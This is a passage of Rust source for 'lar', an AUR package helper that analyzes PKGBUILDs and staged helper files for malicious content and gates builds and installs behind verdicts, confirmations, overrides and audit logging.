//! lar: run once per command, then exit. No daemon.
#![allow(
    clippy::print_stdout,
    clippy::print_stderr,
    reason = "CLI output is the product"
)]
use clap::Parser as _;
use lar_lib::{
    analyzer, aur,
    cli::{Cli, Command, ConfigArgs},
    config::Config,
    logging::{redact, SecurityEvent},
    security::Verdict,
};

fn main() -> color_eyre::Result<()> {
    color_eyre::install()?;
    let cli = match yay_args() {
        Some(cli) => cli,
        None => Cli::parse(),
    };
    let rt = tokio::runtime::Builder::new_multi_thread()
        .enable_all()
        .build()?;
    rt.block_on(async_main(cli))
        .map_err(|e| color_eyre::eyre::eyre!("{e}"))
}

// yay-shaped shortcuts, rewritten to lar commands before clap sees them.
// NOTE: `-Syu`/`-Suy`/`-Sua` are NOT yay-equivalent: they only build+install
// updates for foreign (AUR) packages under LAR's gates. They do not
// refresh pacman databases or upgrade repository packages — run
// `pacman -Syu` separately for that (C2).
// The scan is position-independent and accepts the flags CachyOS
// cachy-update passes ahead of the shorthand (`--color never`,
// `--devel`): `lar --color never --devel -Qua` must work verbatim.
// Anything unrecognized returns None and clap parses (and rejects)
// it — the shim never swallows garbage silently.
fn yay_args() -> Option<Cli> {
    use lar_lib::cli::{ColorWhen, PackageArg, SearchArgs, UpdateArgs};
    let args: Vec<String> = std::env::args().skip(1).collect();
    let mut json = false;
    let mut noconfirm = false;
    let mut devel = false;
    let mut color: Option<ColorWhen> = None;
    let mut shorthand: Option<&str> = None;
    let mut pos: Vec<String> = Vec::new();
    let mut i = 0;
    while i < args.len() {
        let arg = args[i].as_str();
        let (flag, inline) = match arg.split_once('=') {
            Some((f, v)) if f.starts_with("--") => (f, Some(v)),
            _ => (arg, None),
        };
        match flag {
            // `--json=x`-style garbage on valueless flags: refuse to
            // guess; clap produces the honest error.
            "--json" | "--noconfirm" | "--devel" if inline.is_some() => return None,
            "--json" => json = true,
            "--noconfirm" => noconfirm = true,
            "--devel" => devel = true,
            "--color" => {
                let value = match inline {
                    Some(v) => v,
                    None => {
                        i += 1;
                        args.get(i)?.as_str()
                    }
                };
                color = Some(match value {
                    "auto" => ColorWhen::Auto,
                    "always" => ColorWhen::Always,
                    "never" => ColorWhen::Never,
                    _ => return None,
                });
            }
            "-S" | "-Ss" | "-Syu" | "-Suy" | "-Sua" | "-Qua" => {
                // Two shorthands in one invocation: ambiguous, refuse
                // to guess; clap produces the honest error.
                if shorthand.is_some() {
                    return None;
                }
                shorthand = Some(flag);
            }
            other if other.starts_with('-') => return None,
            _ => pos.push(arg.to_owned()),
        }
        i += 1;
    }
    let command = match shorthand? {
        "-S" => match pos.as_slice() {
            [pkg] => Command::Install(PackageArg {
                package: pkg.clone(),
            }),
            _ => return None,
        },
        "-Ss" => match pos.as_slice() {
            [q] => Command::Search(SearchArgs { query: q.clone() }),
            _ => return None,
        },
        "-Syu" | "-Suy" | "-Sua" if pos.is_empty() => {
            Command::Update(UpdateArgs { aur_only: false })
        }
        "-Qua" if pos.is_empty() => Command::Updates,
        _ => return None,
    };
    Some(Cli {
        json,
        noconfirm,
        color,
        devel,
        command,
    })
}

async fn async_main(cli: Cli) -> anyhow::Result<()> {
    let json = cli.json;
    let noconfirm = cli.noconfirm;
    match cli.command {
        Command::Search(a) => {
            let cfg = load_config_readonly();
            let pkgs = aur::search_timeout(&a.query, cfg.network.timeout_secs)
                .await
                .map_err(|e| anyhow::anyhow!("{e}"))?;
            if json {
                println!("{}", serde_json::to_string_pretty(&pkgs)?);
            } else {
                for p in pkgs.iter().take(30) {
                    println!(
                        "{} {} — {}",
                        p.name,
                        p.version,
                        p.description.as_deref().unwrap_or("")
                    );
                }
            }
        }
        Command::Info(a) => {
            let cfg = load_config_readonly();
            let pkg = aur::info_timeout(&a.package, cfg.network.timeout_secs)
                .await
                .map_err(|e| anyhow::anyhow!("{e}"))?;
            if json {
                println!("{}", serde_json::to_string_pretty(&pkg)?);
            } else {
                println!("Name: {}", pkg.name);
                println!("Version: {}", pkg.version);
                for line in lar_lib::reputation::trust_lines(&pkg, lar_lib::reputation::now_unix())
                {
                    println!("{line}");
                }
                println!("Description: {}", pkg.description.as_deref().unwrap_or("—"));
            }
        }
        Command::Inspect(a) => {
            let cfg = load_config_readonly();
            let (report, version, info) = inspect_package(&a.package, &cfg).await?;
            print_report(&report, &version, json, Some(&info))?;
            // Inspect-only event: input_hash + rules_version + backend
            // are recorded; build/install outcomes stay None (not run).
            log_report(&a.package, &version, &report, &backend_label(&cfg), None);
            // R3/D7: BLOCKED exits 10 on inspect unconditionally.
            // `security.block_critical` is deprecated/ignored (retained in
            // the struct for file compat, off the get/set surface) and must
            // never gate this again. `audit` below is the documented
            // distinction: report-only, exit 0, no log — it has no branch.
            if matches!(report.verdict, Verdict::Blocked) {
                std::process::exit(10);
            }
        }
        Command::Build(a) => {
            // F3: strict config for builds (see `load_config_strict`);
            // in `--json` mode the refusal still emits its one document.
            let cfg = match load_config_strict() {
                Ok(cfg) => cfg,
                Err(e) => {
                    if json {
                        print_json_error(&e.to_string())?;
                    }
                    return Err(e);
                }
            };
            run_build_command(&a.package, false, &cfg, json, noconfirm).await?;
        }
        Command::Install(a) => {
            let cfg = match load_config_strict() {
                Ok(cfg) => cfg,
                Err(e) => {
                    if json {
                        print_json_error(&e.to_string())?;
                    }
                    return Err(e);
                }
            };
            run_build_command(&a.package, true, &cfg, json, noconfirm).await?;
        }
        Command::Update(u) => {
            if u.aur_only {
                eprintln!(
                    "warning: --aur-only is deprecated and ignored \
                     (update only handles foreign/AUR packages)"
                );
            }
            let cfg = match load_config_strict() {
                Ok(cfg) => cfg,
                Err(e) => {
                    if json {
                        print_update_json_error(&e.to_string())?;
                    }
                    return Err(e);
                }
            };
            update_flow(json, noconfirm, &cfg).await?;
        }
        Command::Updates => {
            // Query-only (the `-Qua` auto-updater contract): readonly
            // config — a malformed one warns and falls back to defaults
            // instead of failing the check — no prompts, no writes.
            let cfg = load_config_readonly();
            updates_flow(json, &cfg).await?;
        }
        Command::Audit(a) => {
            if let Some(pkg) = a.package.as_deref() {
                let cfg = load_config_readonly();
                let (report, version, info) = inspect_package(pkg, &cfg).await?;
                print_report(&report, &version, json, Some(&info))?;
            } else {
                anyhow::bail!("usage: lar audit <package>");
            }
        }
        Command::Rules(r) => {
            if r.action == "list" {
                if json {
                    // D6(1): one JSON array document of rule objects.
                    let rules: Vec<serde_json::Value> = lar_lib::rules::builtin_rules()
                        .iter()
                        .map(|rule| {
                            serde_json::json!({
                                "id": rule.id,
                                "name": rule.name,
                                "title": rule.title,
                                "severity": format!("{:?}", rule.severity),
                                "action": format!("{:?}", rule.action),
                                "description": rule.description,
                            })
                        })
                        .collect();
                    println!("{}", serde_json::to_string_pretty(&rules)?);
                } else {
                    for rule in lar_lib::rules::builtin_rules() {
                        println!(
                            "{} [{}] {} — {}",
                            rule.id,
                            format!("{:?}", rule.severity).to_lowercase(),
                            rule.title,
                            format!("{:?}", rule.action).to_lowercase()
                        );
                    }
                }
            } else {
                anyhow::bail!("unknown rules action `{}`\nusage: lar rules list", r.action);
            }
        }
        Command::Config(c) => config_command(c, json)?,
        Command::Override(o) => {
            let scope_count = usize::from(o.once)
                + usize::from(o.version.is_some())
                + usize::from(o.hash.is_some());
            if scope_count != 1 {
                anyhow::bail!("pick exactly one scope: --once, --version <v>, or --hash <h>");
            }
            let scope = if o.once {
                "once"
            } else if o.version.is_some() {
                "version"
            } else {
                "hash"
            };
            if scope != "once"
                && !confirm(
                    format!("Override {} for {} ({scope})? [y/N] ", o.rule, o.package).as_str(),
                )
            {
                if json {
                    println!(
                        "{}",
                        serde_json::to_string_pretty(&serde_json::json!({
                            "ok": false, "package": o.package, "rule": o.rule,
                            "scope": scope, "declined": true
                        }))?
                    );
                }
                return Ok(());
            }
            lar_lib::overrides::add(lar_lib::overrides::Override {
                package: o.package.clone(),
                rule: o.rule.clone(),
                scope: scope.to_owned(),
                version: o.version.clone(),
                hash: o.hash.clone(),
            })
            .map_err(|e| anyhow::anyhow!("could not record override: {e}"))?;
            // Via `SecurityEvent::new` so `ts` is the real now_ts()
            // (the previous struct literal hardcoded ts="0").
            let rules = vec![o.rule.clone()];
            let mut ev = SecurityEvent::new(
                &o.package,
                o.version.as_deref().unwrap_or_default(),
                "override",
                &rules,
                0,
            );
            ev.override_scope = Some(scope.to_owned());
            ev.append();
            if json {
                println!(
                    "{}",
                    serde_json::to_string_pretty(&serde_json::json!({
                        "ok": true, "package": o.package, "rule": o.rule, "scope": scope
                    }))?
                );
            } else {
                println!("override recorded ({scope})");
            }
        }
    }
    Ok(())
}

// Read-only paths tolerate bad TOML: warn loudly, use built-in defaults, and
// never write the file back (M2).
fn load_config_readonly() -> Config {
    match Config::load() {
        Ok(cfg) => cfg,
        Err(e) => {
            eprintln!("WARNING: {e}");
            eprintln!(
                "WARNING: continuing with built-in defaults; nothing will be written. \
                 Fix or remove the file."
            );
            Config::default()
        }
    }
}

/// Strict loader for build/install/update (reviewer-2 F3): a malformed
/// or unreadable (non-NotFound) config refuses with the named cause
/// BEFORE any build activity, instead of `load_config_readonly`
/// silently substituting defaults — which downgraded e.g.
/// `backend="bogus", sandbox=true` to an unsandboxed DIRECT build.
/// Readonly fallback remains only for informational commands
/// (search/info/inspect/audit/rules/config get/path), whose output
/// cannot execute build code. `config set` keeps its own loader below;
/// the override-record path consults no config at all.
fn load_config_strict() -> anyhow::Result<Config> {
    Config::load().map_err(|e| {
        anyhow::anyhow!("invalid config: {e}; refusing (fix or remove the config file)")
    })
}

/// The single early-error document for `--json` single-package paths
/// (reviewer-2 F6): paths that bail before `print_report` (strict config
/// refusal, required-reputation refusal) emit exactly this one document
/// on stdout — `{"error":"<named cause>"}` — while keeping the
/// historical nonzero exit. Update uses the batch-shaped variant
/// ([`update_json_error_document`]).
fn print_json_error(message: &str) -> anyhow::Result<()> {
    println!(
        "{}",
        serde_json::to_string_pretty(&serde_json::json!({ "error": message }))?
    );
    Ok(())
}

// `config set` must refuse a config it could not parse: starting from defaults
// would silently overwrite every key that failed to load (M2).
fn load_config_for_write() -> anyhow::Result<Config> {
    Config::load().map_err(|e| {
        anyhow::anyhow!(
            "{e}\nrefusing to overwrite the config; fix or remove the malformed file first"
        )
    })
}

// Turning off a review gate needs an explicit typed yes, the same way
// `security.allow_malware_sources` already does.
fn warn_before_security_downgrade(key: &str, value: &str) -> bool {
    let warning = match (key, value) {
        ("security.allow_malware_sources", "true") => {
            "SUSPICIOUS packages will build without asking. BLOCKED still needs overrides."
        }
        ("security.require_confirm_on_review", "false") => {
            "SUSPICIOUS packages will build without an interactive confirmation."
        }
        _ => return true,
    };
    eprintln!("WARNING: {warning}");
    confirm("Type yes to confirm you understand [y/N] ")
}

fn config_command(c: ConfigArgs, json: bool) -> anyhow::Result<()> {
    let action = c.action.clone().unwrap_or_else(|| "path".to_owned());
    match action.as_str() {
        "path" => {
            let path = Config::user_path().display().to_string();
            if json {
                println!(
                    "{}",
                    serde_json::to_string_pretty(&serde_json::json!({ "path": path }))?
                );
            } else {
                println!("{path}");
            }
        }
        "get" => {
            let key = c.key.unwrap_or_default();
            let cfg = load_config_readonly();
            let Some(value) = cfg.get_setting(&key) else {
                anyhow::bail!(
                    "unknown or non-settable key: {key} (valid: {})",
                    Config::settable_keys().join(", ")
                );
            };
            if json {
                println!(
                    "{}",
                    serde_json::to_string_pretty(
                        &serde_json::json!({ "key": key, "value": value })
                    )?
                );
            } else {
                println!("{key} = {value}");
            }
        }
        "set" => {
            let (Some(key), Some(value)) = (c.key, c.value) else {
                anyhow::bail!("usage: lar config set <section.key> <value>");
            };
            // Refuse a malformed config before prompting: a declined or
            // accepted prompt must never be the step that proceeds to write.
            let mut cfg = load_config_for_write()?;
            if !warn_before_security_downgrade(&key, &value) {
                if json {
                    println!(
                        "{}",
                        serde_json::to_string_pretty(
                            &serde_json::json!({ "ok": false, "key": key, "value": value, "declined": true })
                        )?
                    );
                }
                return Ok(());
            }
            lar_lib::config::apply_set(&mut cfg, &key, &value)
                .map_err(|e| anyhow::anyhow!("{e}"))?;
            cfg.save().map_err(|e| anyhow::anyhow!("{e}"))?;
            if json {
                println!(
                    "{}",
                    serde_json::to_string_pretty(
                        &serde_json::json!({ "ok": true, "key": key, "value": value })
                    )?
                );
            } else {
                println!("{key} = {value}");
            }
        }
        other => anyhow::bail!(
            "unknown config action `{other}`\nusage: lar config get <key>, lar config set <key> <value>, or lar config path"
        ),
    }
    Ok(())
}

/// A package fetched, staged, and analyzed: everything the verdict gates
/// and the build need, resolved once (RPC info + package base + PKGBUILD +
/// helper files) instead of per call-site (C1/O4).
struct AnalyzedPackage {
    version: String,
    /// RPC package row, kept for trust-signal display (maintainer/votes/
    /// age) and the minimum-release-age gate.
    info: aur::AurPackage,
    raw: String,
    /// (staging plan entry, fetched bytes) for every file the PKGBUILD
    /// needs beside it: `install` scriptlet and local `source` entries.
    /// Bytes, not text: binary local sources stage byte-exact (F5).
    files: Vec<(aur::StagedFile, Vec<u8>)>,
    /// Expected artifact stems (`name-[epoch:]ver-rel-arch`) computed
    /// from the parsed globals, for artifact validation (F6).
    expected_artifacts: Vec<String>,
    /// Build dependencies for the G2 deps step: PKGBUILD `makedepends` +
    /// `checkdepends` unioned with RPC `MakeDepends` (cross-checked in
    /// `resolve_and_analyze`; disagreements warn loudly there). Empty on
    /// the parse-failed branch, which never builds.
    build_depends: Vec<String>,
    /// Staged-set SHA-256 (F8) over the PKGBUILD plus every staged
    /// helper, computed at this fetch choke point. `report.input_hash`
    /// carries the same value.
    staged_hash: String,
    /// Set when the PKGBUILD could not be parsed well enough to know what
    /// to stage (or which artifacts to expect). Inspection still reports
    /// the fail-closed parse verdict, but a build must refuse: staging an
    /// unknown file set is exactly the "builds without the intended
    /// helper" failure (C1).
    staged_error: Option<String>,
    /// Analyzed staged `.install` bytes (the globals `install=` file,
    /// when one was staged), threaded to the Generator I root gate for
    /// the embedded-`.INSTALL` SHA-256 comparison. `None` = no staged
    /// scriptlet was analyzed.
    staged_install: Option<Vec<u8>>,
    /// F8: whether the analyzed PKGBUILD declares any VCS source
    /// (`sources_detail` kinds) — the only min-release-age exemption.
    has_vcs_source: bool,
    /// F9: first git repository URL among the analyzed PKGBUILD's
    /// sources, for built-time HEAD resolution in the batch flow.
    vcs_repo_url: Option<String>,
    report: lar_lib::security::AnalysisReport,
}

async fn resolve_and_analyze(package: &str, cfg: &Config) -> anyhow::Result<AnalyzedPackage> {
    let timeout = cfg.network.timeout_secs;
    // Resolve the package base first: split children share the base's
    // git repo, so fetching by child name would 404 (O4).
    let info = aur::info_timeout(package, timeout)
        .await
        .map_err(|e| anyhow::anyhow!("{e}"))?;
    // info_timeout already binds identity; keep the base derivation after it.
    let base = aur::base_or_name(&info);
    let raw = aur::fetch_pkgbuild_for_base_timeout(&base, timeout)
        .await
        .map_err(|e| anyhow::anyhow!("{e}"))?;

    let parsed = match lar_lib::pkgbuild::Pkgbuild::parse(&raw) {
        Ok(p) => p,
        Err(e) => {
            // The analyzer turns this into the fail-closed SUSPICIOUS
            // parse report; staging stays unknown until a human reviews.
            return Ok(AnalyzedPackage {
                version: info.version.clone(),
                info,
                raw: raw.clone(),
                files: Vec::new(),
                build_depends: Vec::new(),
                staged_hash: analyzer::staged_set_hash(&[("PKGBUILD", raw.as_bytes())]),
                expected_artifacts: Vec::new(),
                staged_error: Some(format!("{e}")),
                staged_install: None,
                has_vcs_source: false,
                vcs_repo_url: None,
                report: analyzer::analyze(package, &raw),
            });
        }
    };
    let plan = aur::staging_plan(&parsed.sources, parsed.install_ref.as_deref())
        .map_err(|e| anyhow::anyhow!("cannot stage files for {package}: {e}"))?;
    // F11 aggregate caps: refuse an oversize staged set up front (count)
    // and as bytes land (total), labelled, before any build.
    aur::validate_staged_totals(plan.len(), 0)
        .map_err(|e| anyhow::anyhow!("cannot stage files for {package}: {e}"))?;
    let mut files = Vec::new();
    let mut staged_total_bytes: usize = 0;
    for entry in plan {
        let content = aur::fetch_file_bytes_for_base_timeout(&base, &entry.repo_name, timeout)
            .await
            .map_err(|e| anyhow::anyhow!("{e}"))?
            .ok_or_else(|| {
                anyhow::anyhow!(
                    "PKGBUILD declares {} but package base {base} does not contain it; refusing (fail-closed)",
                    entry.repo_name
                )
            })?;
        staged_total_bytes = staged_total_bytes.saturating_add(content.len());
        files.push((entry, content));
        aur::validate_staged_totals(files.len(), staged_total_bytes)
            .map_err(|e| anyhow::anyhow!("cannot stage files for {package}: {e}"))?;
    }
    // F8: bind the whole staged set (PKGBUILD + helpers, byte-exact)
    // at this single fetch choke point, shared by inspect and build.
    let mut staged_entries: Vec<(&str, &[u8])> = vec![("PKGBUILD", raw.as_bytes())];
    for (entry, content) in &files {
        staged_entries.push((entry.stage_name.as_str(), content.as_slice()));
    }
    let staged_hash = analyzer::staged_set_hash(&staged_entries);
    let report = analyze_with_staged(package, &raw, &parsed, &files, &staged_hash)?;
    // Expected artifact stems are part of staging knowledge: if they
    // cannot be computed, inspection still reports the verdict but a
    // build must refuse (artifacts could not be validated, F6).
    let (expected_artifacts, staged_error) = match lar_lib::makepkg::expected_stems(&parsed.globals)
    {
        Ok(stems) => (stems, None),
        Err(e) => (Vec::new(), Some(format!("{e}"))),
    };
    // G2 deps step input: static PKGBUILD makedepends/checkdepends
    // cross-checked against RPC MakeDepends. The union is checked, so a
    // dep listed by either source is never skipped; a disagreement is a
    // loud warning, not silence.
    let mut parsed_build_depends = parsed.makedepends.clone();
    for dep in &parsed.checkdepends {
        if !parsed_build_depends.contains(dep) {
            parsed_build_depends.push(dep.clone());
        }
    }
    let cross_check = aur::merge_build_depends(&parsed_build_depends, &info);
    if !cross_check.only_in_rpc.is_empty() || !cross_check.only_in_pkgbuild.is_empty() {
        eprintln!(
            "warning: build dependencies in PKGBUILD and AUR RPC disagree for {package} \
             (only in RPC: [{}]; only in PKGBUILD: [{}]); checking the union",
            cross_check.only_in_rpc.join(", "),
            cross_check.only_in_pkgbuild.join(", ")
        );
    }
    let build_depends = cross_check.merged;
    // Root-gate input (Generator I): the staged file the globals
    // `install=` names — the same identification `analyze_with_staged`
    // uses — cloned so the artifact comparison sees exactly the bytes
    // that were analyzed.
    let staged_install = parsed.install_ref.as_deref().and_then(|inst| {
        files
            .iter()
            .find(|(entry, _)| entry.stage_name == inst)
            .map(|(_, content)| content.clone())
    });
    // F8/F9 inputs from the analyzed parse (never the package name).
    let has_vcs_source = parsed.sources_detail.iter().any(|s| s.is_vcs());
    let vcs_repo_url = aur::vcs_repo_url(&parsed.sources);
    Ok(AnalyzedPackage {
        version: info.version.clone(),
        info,
        raw,
        files,
        build_depends,
        staged_hash,
        expected_artifacts,
        staged_error,
        staged_install,
        has_vcs_source,
        vcs_repo_url,
        report,
    })
}

// PKGBUILD verdict merged with every staged helper that can execute: the
// `install` scriptlet always, plus files that are script-classified (by
// shebang — which beats data extensions, F2 — or script extension) or
// invoked as commands from the PKGBUILD function bodies. Data files
// (patches, .desktop, …) and non-script binary assets are staged for
// makepkg but are not treated as code (F5). A non-UTF8 install scriptlet
// cannot be analyzed and refuses fail-closed. The merged report's
// `input_hash` is overwritten with the staged-set hash (F8) covering
// the PKGBUILD and every staged byte — helper findings no longer reuse
// the PKGBUILD-only hash. The staged bytes are also re-verified before
// the build (TOCTOU check in the build-only core).
fn analyze_with_staged(
    package: &str,
    raw: &str,
    parsed: &lar_lib::pkgbuild::Pkgbuild,
    files: &[(aur::StagedFile, Vec<u8>)],
    staged_hash: &str,
) -> anyhow::Result<lar_lib::security::AnalysisReport> {
    let main = analyzer::analyze(package, raw);
    let mut findings = main.findings;
    // Function bodies only (units()[0] is PKGBUILD:global, whose
    // `source=(...)` listing must not count as invocation).
    let bodies: String = parsed
        .units()
        .into_iter()
        .skip(1)
        .map(|(_, body)| body)
        .collect::<Vec<_>>()
        .join("\n");
    for (entry, content) in files {
        let is_install = parsed
            .install_ref
            .as_deref()
            .is_some_and(|inst| inst == entry.stage_name);
        let invoked = aur::invoked_as_command(&bodies, &entry.stage_name);
        let helperish =
            is_install || aur::is_executable_helper_bytes(&entry.stage_name, content, invoked);
        if !helperish {
            if std::str::from_utf8(content).is_err() {
                eprintln!(
                    "warning: staged file {} is binary and was not text-analyzed",
                    entry.stage_name
                );
            }
            continue;
        }
        let text = match std::str::from_utf8(content) {
            Ok(text) => text.to_owned(),
            Err(_) if is_install => {
                anyhow::bail!(
                    "install file {} is not valid UTF-8 text; refusing (cannot analyze the root scriptlet)",
                    entry.stage_name
                );
            }
            Err(_) => String::from_utf8_lossy(content).into_owned(),
        };
        let mut extra = analyzer::analyze_file(package, &entry.stage_name, &text);
        findings.append(&mut extra.findings);
    }
    // Re-deciding with no extra findings is idempotent aside from the
    // hash overwrite, so this also covers the no-helper case.
    Ok(lar_lib::security::AnalysisReport::decide(
        package,
        findings,
        staged_hash,
    ))
}

/// How a gated build/install ended. Single-package commands translate
/// these into the historical exit codes (10/11/20); the update loop
/// translates them into per-package skip/fail counts and keeps going.
enum BuildOutcome {
    Built,
    Installed,
    /// The user said no at a confirmation prompt (ANALYZED proceed or
    /// overridden-BLOCKED confirm; exit 11 standalone, R3/D7).
    Declined,
    /// BLOCKED with no covering override (missing rule IDs; exit 10).
    BlockedMissing(Vec<String>),
    /// SUSPICIOUS declined at the review prompt (exit 11 standalone).
    SuspiciousDeclined,
    /// Deps-consent declined (exit 11 standalone; in the update batch
    /// this remains the historical per-package Failed accounting).
    DepsDeclined(Vec<String>),
    /// Labelled NETWORKED retry declined (exit 11 standalone; update
    /// batch keeps its historical per-package Failed accounting).
    NetworkedRetryDeclined,
    /// Single-install root-gate confirmation declined after a
    /// successful build (exit 11 standalone; build ok / install declined
    /// in the audit log, as the old bail+hint recorded).
    RootGateDeclined,
    /// UNKNOWN verdict refused fail-closed (exit 20 standalone;
    /// reserved/unreachable — `decide()` never yields `Unknown`, R3/D7).
    UnknownRefused,
    /// Update path only: the version re-resolved at build time is no
    /// longer newer than the installed one (F4). (The resolved version
    /// itself is carried by `BuildPhaseOutcome::VersionNowNotNewer`,
    /// which the batch summary reports; single commands ignore it.)
    VersionNowNotNewer,
}

/// Snapshot for the post-outcome audit event (Generator M). Filled in
/// by the build-only core as soon as the analyzed report exists
/// (and refreshed after the reputation consultation, which may change
/// the verdict), then read by the logging wrappers once the
/// outcome is known. `artifact_sha256` is set right after artifacts
/// are collected; the `*_hint` fields let specific bail sites (deps
/// decline, root-gate decline/refusal, declined networked retry)
/// record a more precise outcome than the wrapper's defaults.
struct PendingLog {
    package: String,
    version: String,
    verdict: String,
    rules: Vec<String>,
    score: u32,
    input_hash: String,
    backend: String,
    artifact_sha256: Option<String>,
    build_hint: Option<String>,
    install_hint: Option<String>,
    /// D6(1): the analyzed (post-consultation) report, captured for
    /// the update `--json` document's per-package `report` field. The
    /// update batch reads it out of the pending snapshot via
    /// `build_only_logged`'s sink; single commands ignore it.
    report: Option<lar_lib::security::AnalysisReport>,
}

impl PendingLog {
    fn new(
        package: &str,
        version: &str,
        report: &lar_lib::security::AnalysisReport,
        backend: String,
    ) -> Self {
        let mut pending = Self {
            package: package.to_owned(),
            version: version.to_owned(),
            verdict: String::new(),
            rules: Vec::new(),
            score: 0,
            input_hash: String::new(),
            backend,
            artifact_sha256: None,
            build_hint: None,
            install_hint: None,
            report: None,
        };
        pending.refresh(report);
        pending
    }

    fn refresh(&mut self, report: &lar_lib::security::AnalysisReport) {
        self.verdict = format!("{:?}", report.verdict);
        self.rules = report.findings.iter().map(|f| f.rule_id.clone()).collect();
        self.score = report.score;
        self.input_hash = report.input_hash.clone();
        self.report = Some(report.clone());
    }
}

/// What a finished build-only core produced (Generator N): either a
/// fully built + inspected package awaiting an install decision, or
/// one of the historical non-built outcomes. The single build/install
/// commands map these onto [`BuildOutcome`] after their own install
/// step; the update batch maps them onto per-package summary records.
enum BuildPhaseOutcome {
    Built(Box<BuiltPackage>),
    Declined,
    BlockedMissing(Vec<String>),
    SuspiciousDeclined,
    /// Deps-consent declined; carries the missing repo deps it refused
    /// to install (threaded to exit 11 standalone, R3/D7).
    DepsDeclined(Vec<String>),
    /// Labelled NETWORKED retry declined (exit 11 standalone).
    NetworkedRetryDeclined,
    UnknownRefused,
    VersionNowNotNewer(String),
}

/// A package built by the build-only core: validated artifacts
/// (retained copies in the batch flow, build-dir paths for a single
/// command), their Generator I inspection reports, the staged set for
/// the post-install cache baseline, and the pending audit snapshot.
/// The core records I findings here and decides nothing about
/// installing; gate enforcement is the caller's step (single install:
/// per-artifact fresh confirm/refusal exactly as before; batch: the
/// summary). `_build_dir` keeps the throwaway build dir (and, for a
/// single command, the artifacts inside it) alive until the caller is
/// done installing.
struct BuiltPackage {
    package: String,
    artifacts: Vec<std::path::PathBuf>,
    reports: Vec<lar_lib::package::ArtifactReport>,
    baseline_set: Vec<(String, Vec<u8>)>,
    /// Batch flow only: the retained per-package dir the artifacts
    /// were copied to (kept on decline/failure, removed after a
    /// successful install).
    retained_dir: Option<std::path::PathBuf>,
    /// Batch flow only: HEAD to record after a successful install,
    /// decided by `aur::vcs_record_head` from the plan/built PKGBUILD
    /// hashes + built-time resolution (F9) — never a bare plan stamp.
    vcs_head: Option<String>,
    /// PKGBUILD-only staged-set hash of the built PKGBUILD (F9 binding:
    /// plan-time HEADs are reusable only when this matches the plan).
    pkgbuild_hash: String,
    /// First git source URL of the built PKGBUILD, when any (F9
    /// built-time resolution input).
    vcs_repo_url: Option<String>,
    /// Digest over the artifacts as inspected (F10): recomputed over
    /// the retained files at the batch install decision and compared.
    artifact_digest: Option<String>,
    /// Audit snapshot moved in by the batch wrapper once the build
    /// phase ends; logged when the batch install decision is final.
    pending: Option<PendingLog>,
    #[allow(
        dead_code,
        reason = "tempdir handle keeps the build dir alive until the install decision"
    )]
    _build_dir: tempfile::TempDir,
}

/// Maps a build-phase outcome onto the historical outcome vocabulary
/// (`Built` for a completed build, before any install step).
fn map_phase_outcome(outcome: &BuildPhaseOutcome) -> BuildOutcome {
    match outcome {
        BuildPhaseOutcome::Built(_) => BuildOutcome::Built,
        BuildPhaseOutcome::Declined => BuildOutcome::Declined,
        BuildPhaseOutcome::BlockedMissing(missing) => BuildOutcome::BlockedMissing(missing.clone()),
        BuildPhaseOutcome::SuspiciousDeclined => BuildOutcome::SuspiciousDeclined,
        BuildPhaseOutcome::DepsDeclined(list) => BuildOutcome::DepsDeclined(list.clone()),
        BuildPhaseOutcome::NetworkedRetryDeclined => BuildOutcome::NetworkedRetryDeclined,
        BuildPhaseOutcome::UnknownRefused => BuildOutcome::UnknownRefused,
        BuildPhaseOutcome::VersionNowNotNewer(_) => BuildOutcome::VersionNowNotNewer,
    }
}

/// Maps a finished build/install outcome onto the audit-log outcome
/// vocabulary (`ok` / `declined` / `blocked` / `failed` /
/// `skipped-not-requested`). `None` is the `Err` case:
/// - `Installed` -> build `ok`, install `ok`
/// - `Built` -> build `ok`, install `skipped-not-requested`
/// - `Declined` / `SuspiciousDeclined` / `DepsDeclined` /
///   `NetworkedRetryDeclined` -> build `declined`
/// - `RootGateDeclined` -> build `ok`, install `declined` (the build
///   succeeded; only the fresh root confirmation was refused)
/// - `BlockedMissing` / `UnknownRefused` -> build `blocked`
/// - `VersionNowNotNewer` -> build `failed` (the update loop counts it
///   as failed; nothing was built or installed)
/// - `None` (`Err`) -> hints win when set; otherwise a produced
///   artifact means the build itself succeeded (`ok`) and the install
///   step failed, while no artifact means the build failed and install
///   was never reached (`skipped-not-requested`).
fn outcome_labels2(
    outcome: Option<&BuildOutcome>,
    install_requested: bool,
    ctx: &PendingLog,
) -> (String, String) {
    match outcome {
        Some(BuildOutcome::Installed) => ("ok".to_owned(), "ok".to_owned()),
        Some(BuildOutcome::Built) => ("ok".to_owned(), "skipped-not-requested".to_owned()),
        Some(
            BuildOutcome::Declined
            | BuildOutcome::SuspiciousDeclined
            | BuildOutcome::DepsDeclined(_)
            | BuildOutcome::NetworkedRetryDeclined,
        ) => ("declined".to_owned(), "skipped-not-requested".to_owned()),
        Some(BuildOutcome::RootGateDeclined) => ("ok".to_owned(), "declined".to_owned()),
        Some(BuildOutcome::BlockedMissing(_) | BuildOutcome::UnknownRefused) => {
            ("blocked".to_owned(), "skipped-not-requested".to_owned())
        }
        Some(BuildOutcome::VersionNowNotNewer) => {
            ("failed".to_owned(), "skipped-not-requested".to_owned())
        }
        None => {
            let build = ctx.build_hint.clone().unwrap_or_else(|| {
                if ctx.artifact_sha256.is_some() {
                    "ok".to_owned()
                } else {
                    "failed".to_owned()
                }
            });
            let install = ctx.install_hint.clone().unwrap_or_else(|| {
                if install_requested && ctx.artifact_sha256.is_some() {
                    "failed".to_owned()
                } else {
                    "skipped-not-requested".to_owned()
                }
            });
            (build, install)
        }
    }
}

/// Writes the single post-outcome audit event for a pending snapshot
/// (Generator M/N): the event construction shared by the single-command
/// wrapper and the batch flow's per-package final logging.
fn log_pending(ctx: &PendingLog, build_outcome: String, install_outcome: String) {
    let mut ev = SecurityEvent::new(
        &ctx.package,
        &ctx.version,
        &ctx.verdict,
        &ctx.rules,
        ctx.score,
    )
    .with_input_hash(ctx.input_hash.clone())
    .with_rules_version(lar_lib::rules::RULES_VERSION)
    .with_backend(ctx.backend.clone())
    .with_outcomes(Some(build_outcome), Some(install_outcome));
    if let Some(digest) = &ctx.artifact_sha256 {
        ev = ev.with_artifact_sha256(digest.clone());
    }
    ev.append();
}

/// F17 + J2 baseline write, shared by single and batch installs: the
/// whole staged set becomes the next diff baseline only after a
/// consented, successful build/install. A write failure after success
/// is loud but never retroactively fails the install.
fn write_staged_cache(pkg: &str, baseline_set: &[(String, Vec<u8>)]) {
    if let Err(e) = aur::cache_staged(pkg, baseline_set) {
